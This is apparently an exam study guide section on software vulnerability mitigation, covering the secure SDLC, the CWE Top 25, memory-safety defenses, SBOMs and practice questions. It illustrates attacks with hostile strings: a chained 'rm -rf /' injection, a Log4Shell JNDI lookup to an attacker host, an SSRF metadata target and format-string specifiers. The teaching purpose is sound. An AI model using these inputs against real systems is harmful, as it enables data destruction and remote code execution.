# Section 32: Mitigate Software Vulnerabilities and Attacks

## Section Title & Core Concept

**Core Concept:** Most modern breaches exploit software flaws — bugs in C/C++ memory handling, careless string parsing, missing validation, vulnerable open-source dependencies, or insecure default configurations. **Software vulnerability mitigation** is the discipline of *designing, coding, building, deploying, and operating* applications to minimize and contain those flaws. The CySA+ exam tests both the **categories of bugs** (CWE Top 25, OWASP-style) and the **layered defenses** (secure SDLC, exploit mitigations like DEP/ASLR, dependency scanning, SBOMs, code signing).

---

## Detailed Breakdown

### 1. Secure Software Development Lifecycle (SSDLC)

A regular SDLC has phases: **Plan → Design → Develop → Test → Deploy → Maintain**. The *secure* version inserts security at every phase — sometimes called **"shift-left."**

| SDLC Phase | Security Activity |
|---|---|
| **Plan / Requirements** | Risk assessment, security requirements, compliance scoping |
| **Design** | **Threat modeling** (STRIDE/PASTA/DREAD/Attack Trees), secure architecture review |
| **Develop** | Secure coding standards, peer review, static analysis (SAST) on PRs |
| **Test** | DAST, IAST, fuzzing, penetration testing, dependency scanning (SCA) |
| **Deploy** | Hardened images, signed artifacts, IaC scanning, secrets scanning |
| **Maintain** | Patch management, monitoring, bug bounty, IR, retirement |

Frameworks:
- **Microsoft SDL** (the original).
- **OWASP SAMM (Software Assurance Maturity Model)**.
- **BSIMM (Building Security In Maturity Model)**.
- **NIST SSDF (SP 800-218)** — Secure Software Development Framework, mandatory for federal vendors per EO 14028.

### 2. Threat Modeling — Find Bugs Before They Exist

Pick one of these approaches; the exam favors **STRIDE**.

- **STRIDE (Microsoft):** Spoofing, Tampering, Repudiation, Information disclosure, DoS, Elevation of privilege.
- **PASTA (Process for Attack Simulation and Threat Analysis):** 7-stage risk-centric.
- **DREAD:** scoring system — Damage, Reproducibility, Exploitability, Affected users, Discoverability.
- **Attack Trees:** root goal → branches of methods.
- **LINDDUN:** privacy-focused (Linkability, Identifiability, Non-repudiation, Detectability, Disclosure, Unawareness, Non-compliance).

### 3. The CWE Top 25 — Most Dangerous Software Weaknesses (memorize highlights)

CWE = **Common Weakness Enumeration**. The Top 25 (MITRE/CISA, refreshed annually) is a superset of the OWASP Top 10. High-yield items:

| CWE | Name |
|---|---|
| CWE-79 | **Cross-Site Scripting (XSS)** |
| CWE-787 | **Out-of-bounds Write** |
| CWE-89 | **SQL Injection** |
| CWE-416 | **Use After Free** |
| CWE-78 | **OS Command Injection** |
| CWE-20 | **Improper Input Validation** |
| CWE-125 | **Out-of-bounds Read** |
| CWE-22 | **Path Traversal** |
| CWE-352 | **Cross-Site Request Forgery (CSRF)** |
| CWE-434 | **Unrestricted Upload of File with Dangerous Type** |
| CWE-862 | **Missing Authorization** |
| CWE-476 | **NULL Pointer Dereference** |
| CWE-287 | **Improper Authentication** |
| CWE-190 | **Integer Overflow or Wraparound** |
| CWE-502 | **Deserialization of Untrusted Data** |
| CWE-77 | **Command Injection** |
| CWE-119 | **Improper Restriction of Operations within Memory Buffer (Buffer Overflow)** |
| CWE-798 | **Hardcoded Credentials** |
| CWE-918 | **Server-Side Request Forgery (SSRF)** |
| CWE-306 | **Missing Authentication for Critical Function** |
| CWE-362 | **Concurrent Execution / Race Condition (TOCTOU)** |
| CWE-269 | **Improper Privilege Management** |
| CWE-94 | **Code Injection** |
| CWE-863 | **Incorrect Authorization** |
| CWE-276 | **Incorrect Default Permissions** |

(OWASP Top 10 covered in Section 33.)

### 4. Memory-Corruption Vulnerabilities (deep dive)

Most are C/C++ issues; rarely affect memory-safe languages (Rust, Go, Java, Python, C#).

| Bug | What happens | Defense |
|---|---|---|
| **Buffer Overflow (stack/heap)** | Writes past buffer end | Bounds checking, safe APIs (`strncpy_s`), DEP, ASLR, stack canaries, CFG |
| **Integer Overflow / Underflow** | Math wraps, leading to small allocation + big copy | Use safe-int libraries, `_s` functions, signed checks |
| **Format String** | `printf(user_input)` reads/writes arbitrary memory | Always pass format strings as literals: `printf("%s", input)` |
| **Use-After-Free (UAF)** | Free, then reuse the dangling pointer | Set pointer NULL after free; smart pointers; UAF mitigations like Edge MarA |
| **Double Free** | free()d twice corrupts heap | `free()` once, set NULL |
| **NULL Pointer Dereference** | Crash / DoS | Null checks; defensive coding |
| **Out-of-Bounds Read/Write** | Read/write outside allowed range | Bounds checks, fuzzing, sanitizers (ASan) |
| **Type Confusion** | Object treated as wrong type | Strongly typed languages, safe casting |
| **Race Condition / TOCTOU** | Time-of-check vs time-of-use mismatch | Atomic operations, file descriptors, mutexes |
| **Memory Leak** | Not freed → DoS over time | RAII, GC, leak sanitizers |
| **Stack Exhaustion** | Deep recursion blows stack | Iterative algorithms, recursion limits |

#### Compiler / OS Mitigations
- **DEP / NX (Data Execution Prevention)** — RAM pages marked non-executable.
- **ASLR (Address Space Layout Randomization)** — randomize base addresses of stack, heap, libs.
- **Stack Canaries / SSP** — guard value before return address.
- **Control-Flow Integrity (CFI / Intel CET / Microsoft CFG)** — restrict indirect calls to valid targets.
- **Hardened heap allocators** (Scudo, mimalloc, GWP-ASan).
- **Memory tagging (ARM MTE)** — tag bytes; tag mismatch = crash.
- **Compiler sanitizers** (ASan, UBSan, MSan, TSan) for development.

### 5. Other Common Software Weaknesses

#### A. Injection-class (the OWASP Top spot for years)
- **SQL Injection** — see Section 33.
- **OS Command Injection** — `os.system("ping " + user)` lets attackers chain `; rm -rf /`. Defense: never concatenate; use parameterized APIs (`subprocess.run([...], shell=False)`).
- **LDAP Injection**, **NoSQL Injection**, **XPath Injection**, **Template Injection (SSTI)**, **HQL/ORM Injection**.

#### B. Insecure Deserialization
Apps that load attacker-controlled serialized objects (Java, Python pickle, .NET formatters) can execute code on deserialization. Famous: **Insecure Deserialization in Apache Commons Collections** chain. Defense: avoid native deserialization; allow-list classes; use safer formats (JSON, MessagePack with schema).

#### C. SSRF (Server-Side Request Forgery)
App fetches URL provided by user → attacker pivots to internal services (`http://169.254.169.254/`, AWS metadata). Defense: allow-listed outbound destinations, block link-local addresses, **IMDSv2** in AWS.

#### D. XXE (XML External Entity)
XML parser resolves external entities, leaking files. Defense: disable external entity processing in the parser config.

#### E. Server-Side Template Injection (SSTI)
Insertion into Jinja2/Twig/FreeMarker templates executes server-side. Defense: avoid user input in templates.

#### F. Race Conditions / TOCTOU
Concurrent access between privilege check and use. Defense: atomic syscalls (`open` then `fstat`), locks.

#### G. Hardcoded / Embedded Credentials
Secrets in source code or binaries. Defense: secrets manager, scanning (truffleHog, Gitleaks).

#### H. Improper Error Handling
Stack traces leak internal paths, queries. Defense: generic error pages, log details server-side.

#### I. Logic Flaws / Business Logic
"Buy negative quantity → refund," "skip a wizard step." Hard to detect by tools; manual review essential.

#### J. Missing / Improper Authentication & Authorization
Tested in IAM (Section 26) — but in app code: every endpoint must check the token + scope.

#### K. Improper Crypto Use
"Rolling your own crypto," weak random (`Math.random()` for tokens), small key sizes, ECB usage.

### 6. Software Composition Analysis (SCA) & SBOM

Modern apps are **80–90% open-source code** by line count. A vulnerability in a transitive dependency (e.g., **Log4Shell / CVE-2021-44228**) is *your* vulnerability.

- **SCA tools:** Snyk, OWASP Dependency-Check, GitHub Dependabot, Sonatype Nexus IQ, Black Duck, JFrog Xray.
- **SBOM (Software Bill of Materials)** — formal inventory of components. Formats: **SPDX, CycloneDX, SWID**. EO 14028 mandates SBOMs for federal sellers.
- **Dependency confusion / typosquatting** — malicious packages with similar names; pin versions, internal registry, namespacing.

### 7. Code-Signing & Build Pipeline Integrity

- **Code signing** with vendor cert proves authenticity + integrity of binaries (Authenticode, GPG-signed releases, Apple notarization).
- **Reproducible builds** ensure source → identical binary regardless of build host.
- **Supply-chain attacks**: SolarWinds (2020), Codecov, Kaseya, 3CX. Defenses include **SLSA (Supply-chain Levels for Software Artifacts)** — Levels 1–4 of build integrity.
- **Sigstore / Cosign** for free signing of OSS artifacts; **in-toto** for build attestations.

### 8. Static, Dynamic, IAST, and Fuzzing Tools (full coverage in Section 34)

Quick mention here:
- **SAST** — analyze source code (SonarQube, Checkmarx, Fortify, Semgrep, CodeQL).
- **DAST** — exercise running app (ZAP, Burp, Acunetix).
- **IAST** — instruments app at runtime (Contrast).
- **RASP** — runtime self-protection (Imperva, Sysdig).
- **Fuzzing** — randomized inputs (AFL++, libFuzzer, OSS-Fuzz, BooFuzz).

### 9. Container & Pipeline Hardening

- Minimal base images (distroless, scratch, Alpine).
- Don't run as root inside the container; drop unnecessary Linux capabilities.
- Sign images and verify with admission controllers (Cosign + policy).
- Patch images on a cadence; rebuild rather than `apt upgrade` in place.
- Scan IaC (Terraform/CloudFormation) with Checkov, tfsec, KICS.
- Lock down CI/CD secrets and access; **OIDC federation** instead of long-lived keys.

### 10. Secure Coding Standards & Resources

- **CERT C / C++ / Java Secure Coding Standards**.
- **OWASP Cheat Sheets** (Input Validation, Output Encoding, Authentication, Crypto, etc.).
- **OWASP ASVS (Application Security Verification Standard)** — testable security requirements.
- **MITRE ATT&CK for Application Security** mapping.
- **NIST 800-218 SSDF**.

### 11. Mitigation Mindset by Category

| Category | First Defense | Second Defense |
|---|---|---|
| Memory bugs | Memory-safe language (Rust/Go), or hardened C with sanitizers | DEP/ASLR/CFI |
| Injection | Parameterized queries, escape APIs | WAF, input allow-list |
| Auth/Authorization | Centralized middleware, token + scope check | MFA, audit |
| Deserialization | Don't deserialize untrusted data | Allow-list classes |
| SSRF/XXE | Disable risky parser features, allow-list URLs | Network egress controls |
| Logic flaws | Threat modeling + code review | Manual pen testing |
| Dependencies | SCA + SBOM + auto-PR updates | Pinned versions, internal registry |
| Build pipeline | SLSA + signed artifacts | Reproducible builds, secrets vault |

---

## SOC L1 Analogy

A **Splunk** EDR alert: *"java.exe spawned cmd.exe and PowerShell with base64-encoded payload from a Tomcat server in DMZ."*

1. You recognize the chain — Java → cmd → PowerShell from a web server is a classic **server-side exploit** signature.
2. **Wireshark** packet capture from minutes earlier shows a POST to `/login` with a JNDI lookup string `${jndi:ldap://attacker.tld/x}`. **Log4Shell (CVE-2021-44228)** is the immediate hypothesis.
3. Your **SBOM database** confirms the Tomcat host runs `log4j-core 2.14.1` — vulnerable.
4. You map MITRE ATT&CK: **T1190 (Exploit Public-Facing Application)** → **T1059.001 (PowerShell)** → potential **T1071 (C2)**.
5. Containment: WAF rule blocking `${jndi:` patterns (virtual patch), isolate the host, kick off IR for evidence preservation, validate DEP/ASLR didn't help here (it doesn't — Log4Shell is an *application* bug not memory corruption).
6. Long-term remediation: upgrade Log4j to 2.17.x, enable strict SCA scans on every PR, add **SBOM + SLSA L2** controls so the next vulnerable dependency is caught at build time.

That's the entire mitigation stack — SBOM, SCA, WAF, EDR, network segmentation, IR — converging on a single CWE-502/CWE-94 issue in a third-party library.

---

## Mnemonics / Cheat Sheet

- **SSDLC shift-left motto:** "**Build security in, don't bolt it on.**"
- **Threat-model framework menu:** **"S-P-D-A-L"** → STRIDE, PASTA, DREAD, Attack-tree, LINDDUN.
- **Top memory bug cluster:** **"BUFNOT"** → **B**uffer overflow, **U**se-after-free, **F**ormat string, **N**ull deref, **O**OB read/write, **T**OCTOU.
- **Compiler/OS exploit mitigations:** **"DASCS"** → **D**EP, **A**SLR, **S**tack canaries, **C**FI/CFG, **S**anitizers.
- **OWASP-style supply chain triple:** **"SCA + SBOM + Sign"**.
- **SBOM formats:** **"SPDX / CycloneDX / SWID"**.
- **SSDF home:** **NIST SP 800-218**.
- **Log4Shell CVE:** **CVE-2021-44228** (memorize — used as a concrete example a lot).
- **Code-signing duo:** **"Authenticode (Windows) / Notarization (Apple)"**.
- **Memory-safe language list:** Rust, Go, Java, C#, Python (no manual memory bugs).

---

## 5 Practice Questions

**Q1.** A C application receives a length value from network input, allocates `(length + 16)` bytes, then copies `length` bytes from the network into the buffer. The product is occasionally crashing on attacker-supplied huge `length` values. Which CWE BEST matches the underlying flaw?
A. CWE-79 (Cross-Site Scripting)
B. CWE-190 (Integer Overflow or Wraparound) leading to a buffer overflow
C. CWE-352 (CSRF)
D. CWE-89 (SQL Injection)

**Q2.** Which combination provides defense-in-depth specifically against memory-corruption exploits in a legacy C/C++ binary?
A. WAF + DLP + DKIM
B. DEP + ASLR + Stack Canaries + CFI
C. Dependency scanning + SBOM
D. RBAC + MFA + SSO

**Q3.** A developer writes `printf(user_input);` rather than `printf("%s", user_input);`. Which class of vulnerability is introduced and what is the BEST mitigation?
A. SQL Injection — use parameterized queries
B. Format String vulnerability — always pass a constant format string and the variable as an argument
C. Race condition — use a mutex
D. CSRF — add anti-CSRF tokens

**Q4.** Which artifact is now mandated for federal-government software vendors and helps consumers understand the open-source components inside a product?
A. POA&M
B. SBOM (Software Bill of Materials)
C. SOC 2 Type II
D. SLA

**Q5.** During design review, the team uses STRIDE to model threats. They identify that a privileged service can be invoked by any caller without proof of identity. Which STRIDE category does this BEST represent?
A. Spoofing
B. Tampering
C. Information disclosure
D. Elevation of Privilege

---

### Answer Key & Detailed Explanations

**Q1 — B. CWE-190 (Integer Overflow) leading to a buffer overflow.**
Classic pattern: `length + 16` wraps around for a huge unsigned value, allocating a *small* buffer; then `length` bytes are copied → heap overflow. CWE-190 is the root cause; CWE-787 / CWE-119 (out-of-bounds write / buffer overflow) is the secondary. (A), (C), (D) are unrelated bug classes.

**Q2 — B. DEP + ASLR + Stack Canaries + CFI.**
These four are the canonical compiler/OS-level memory-corruption mitigations. WAF/DLP/DKIM (A) are network/email-layer controls. Dep scanning + SBOM (C) target supply-chain bugs, not memory exploitation. IAM controls (D) protect identity not memory.

**Q3 — B. Format String vulnerability — always pass a constant format string and the variable as an argument.**
`printf(user_input)` lets attackers embed `%n` to write arbitrary memory or `%x` to leak stack values. The fix is always `printf("%s", user_input)` or higher-level safe APIs.

**Q4 — B. SBOM (Software Bill of Materials).**
US Executive Order 14028 (May 2021) and follow-on guidance (NIST 800-218 / OMB M-22-18) require SBOMs for federal-government software suppliers. POA&M is FISMA remediation tracking. SOC 2 Type II is an audit report. SLA is a service contract.

**Q5 — A. Spoofing.**
The threat is that an unauthenticated caller can *pretend* to be authorized — that's identity-spoofing. Tampering modifies data. Information disclosure leaks data. Elevation of Privilege is a *legitimate but limited* user gaining higher privileges, which is closer if the question said "limited user becomes admin." Pure missing authentication = Spoofing.

---

> **Section 32 takeaway for the exam:** Recognize the **CWE Top 10 by ID** (especially 79, 89, 787, 416, 22, 352, 502, 434, 798, 918). Pair every memory bug with its **DASCS** mitigation. Pair every injection bug with **parameterization / output encoding**. Memorize **SBOM/SLSA/SCA** as the supply-chain trio. And remember: **memory-safe languages eliminate entire bug classes** — when the question allows it, that's the cleanest answer.
